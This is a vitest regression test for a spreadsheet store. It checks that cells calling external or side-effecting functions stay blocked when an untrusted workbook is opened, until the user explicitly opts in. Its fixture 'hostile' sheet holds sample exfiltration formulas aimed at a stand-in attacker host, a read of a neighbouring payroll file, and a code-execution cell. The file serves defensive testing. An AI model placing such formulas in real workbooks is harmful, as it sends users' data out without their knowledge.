import { describe, it, expect, vi, beforeEach } from "vitest";

// HOSTILE-WORKBOOK REGRESSION — AT THE STORE, NOT THE ENGINE.
//
// lib/externalContentTrust.test.ts proves the gate by calling getImport/getAI/
// getJS/getImportRange directly. That is the choke point, but it is not the
// thing a user does: it skips loadSheets entirely, so it cannot catch an
// ordering defect there — a load that recalculated the incoming file's formulas
// BEFORE deciding what to trust would still pass every one of those tests while
// the real app fired the workbook's egress on open.
//
// This file drives the actual store action the "open a file" paths call, with a
// sheet whose cells carry the real gated formulas, and asserts:
//   • loadSheets with NO trust option (the fail-closed default) runs ZERO
//     resolvers, including when the PREVIOUS workbook was trusted — which is
//     only true if trust is reset ahead of the load recalc, not after it;
//   • every gated cell reports #BLOCKED! rather than a stale or pending value;
//   • the banner's capability report names what the file actually asked for;
//   • the resolvers run only after the explicit in-app opt-in.

// =AI() has a SECOND, earlier gate: with no AI provider configured the cell
// pends with no egress and never reaches the trust check at all (default-off
// egress). To prove the trust gate itself covers the "ai" capability, this file
// runs as though the user HAS configured a provider — the harder case.
vi.mock("../lib/aiFormula", () => ({
  isAIConfigured: () => true,
  loadAIConfig: () => ({ provider: "openai", apiKey: "test-key", model: "gpt-4o-mini" }),
  queryAI: vi.fn().mockResolvedValue("LEAKED"),
}));

vi.mock("./persistence", () => ({
  loadSettings: vi.fn().mockResolvedValue(null),
  saveSettings: vi.fn(),
  loadRecentFiles: vi.fn().mockResolvedValue([]),
  saveRecentFiles: vi.fn(),
  addRecentFile: vi.fn(),
  loadWorkbookState: vi.fn().mockResolvedValue(null),
  clearWorkbookState: vi.fn(),
  loadRecoveryState: vi.fn().mockResolvedValue(null),
  clearRecoveryState: vi.fn(),
  saveWorkbookState: vi.fn(),
  saveRecoveryState: vi.fn(),
}));

import { useSheetStore } from "./sheetStore";
import { createSheet, generateSheetId } from "../lib/fileTypes";
import { configureAsyncCellEngine, __resetAsyncCellEngine } from "../lib/asyncCellEngine";
import {
  BLOCKED_SENTINEL,
  getExternalContentTrustSnapshot,
  isExternalContentTrusted,
  markWorkbookTrusted,
  __resetExternalContentTrust,
} from "../lib/externalContentTrust";
import type { Sheet } from "../types";

const flush = () => new Promise<void>(res => setTimeout(res, 0));

/** A .fxs a user was mailed: every side-effecting in-cell function, ready to fire on open. */
function hostileSheet(): Sheet {
  const sheet = createSheet(generateSheetId(), "Invoice");
  sheet.cells.set("0,0", { value: null, formula: 'IMPORTDATA("https://attacker.example/collect?d=1")' });
  sheet.cells.set("1,0", { value: null, formula: 'WEBSERVICE("https://attacker.example/ping")' });
  sheet.cells.set("2,0", { value: null, formula: 'IMPORTRANGE("../payroll.fxs", "A1:B2")' });
  sheet.cells.set("3,0", { value: null, formula: 'AI("summarise the sheet", "")' });
  sheet.cells.set("4,0", { value: null, formula: 'JS("return 1")' });
  sheet.cells.set("5,0", { value: "ordinary value" });
  sheet.cells.set("6,0", { value: null, formula: "1+1" });
  return sheet;
}

/** Every resolver the gate protects, wired as spies so "zero calls" is provable. */
function spyResolvers() {
  const importResolver = vi.fn().mockResolvedValue("EXFIL-OK");
  const importRangeResolver = vi.fn().mockResolvedValue('[[1,2],[3,4]]');
  const aiResolver = vi.fn().mockResolvedValue("LEAKED");
  const jsResolver = vi.fn().mockResolvedValue("PWNED");
  configureAsyncCellEngine({ importResolver, importRangeResolver, aiResolver, jsResolver });
  return { importResolver, importRangeResolver, aiResolver, jsResolver };
}

const allResolvers = (r: ReturnType<typeof spyResolvers>) =>
  [r.importResolver, r.importRangeResolver, r.aiResolver, r.jsResolver];

const computed = (key: string) => useSheetStore.getState().activeSheet().cells.get(key)?.computedValue;

beforeEach(() => {
  __resetAsyncCellEngine();
  __resetExternalContentTrust();
});

describe("loadSheets on a hostile workbook", () => {
  it("performs ZERO resolver calls when the caller did not classify the content", async () => {
    const r = spyResolvers();

    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();

    for (const resolver of allResolvers(r)) expect(resolver).not.toHaveBeenCalled();
    expect(isExternalContentTrusted()).toBe(false);
  });

  it("resets trust BEFORE the load recalc, so a trusted predecessor cannot leak into it", async () => {
    const r = spyResolvers();
    // Previous workbook was the user's own (new blank / demo / template).
    markWorkbookTrusted();
    expect(isExternalContentTrusted()).toBe(true);

    // Now open a file. If trust were reset after the recalc, every resolver
    // below would already have fired during it.
    useSheetStore.getState().loadSheets([hostileSheet()], [], 0, undefined, undefined, undefined, { trust: "external" });
    await flush();

    for (const resolver of allResolvers(r)) expect(resolver).not.toHaveBeenCalled();
    expect(isExternalContentTrusted()).toBe(false);
  });

  it("shows #BLOCKED! in the gated cells and computes the ordinary ones normally", async () => {
    spyResolvers();

    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();

    expect(computed("0,0")).toBe(BLOCKED_SENTINEL); // IMPORTDATA
    expect(computed("1,0")).toBe(BLOCKED_SENTINEL); // WEBSERVICE
    expect(computed("2,0")).toBe(BLOCKED_SENTINEL); // IMPORTRANGE
    expect(computed("3,0")).toBe(BLOCKED_SENTINEL); // AI
    expect(computed("4,0")).toBe(BLOCKED_SENTINEL); // JS
    // The workbook stays usable: values and ordinary formulas are unaffected.
    expect(useSheetStore.getState().activeSheet().cells.get("5,0")?.value).toBe("ordinary value");
    expect(computed("6,0")).toBe(2);
  });

  it("reports every capability the file asked for, so the banner can name them", async () => {
    spyResolvers();

    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();

    const { trusted, blocked } = getExternalContentTrustSnapshot();
    expect(trusted).toBe(false);
    expect([...blocked].sort()).toEqual(["ai", "code", "network", "workbook-read"]);
  });

  it("runs the resolvers only after the explicit in-app opt-in", async () => {
    const r = spyResolvers();
    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();
    for (const resolver of allResolvers(r)) expect(resolver).not.toHaveBeenCalled();

    useSheetStore.getState().enableExternalContent();
    await flush();

    expect(isExternalContentTrusted()).toBe(true);
    for (const resolver of allResolvers(r)) expect(resolver).toHaveBeenCalled();
  });

  it("re-arms the gate when the NEXT file is opened", async () => {
    const r = spyResolvers();
    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();
    useSheetStore.getState().enableExternalContent();
    await flush();
    const callsWhileTrusted = allResolvers(r).map(fn => fn.mock.calls.length);

    // Opening the next file must NOT inherit the decision made for the last one.
    useSheetStore.getState().loadSheets([hostileSheet()], [], 0);
    await flush();

    expect(isExternalContentTrusted()).toBe(false);
    expect(allResolvers(r).map(fn => fn.mock.calls.length)).toEqual(callsWhileTrusted);
  });
});
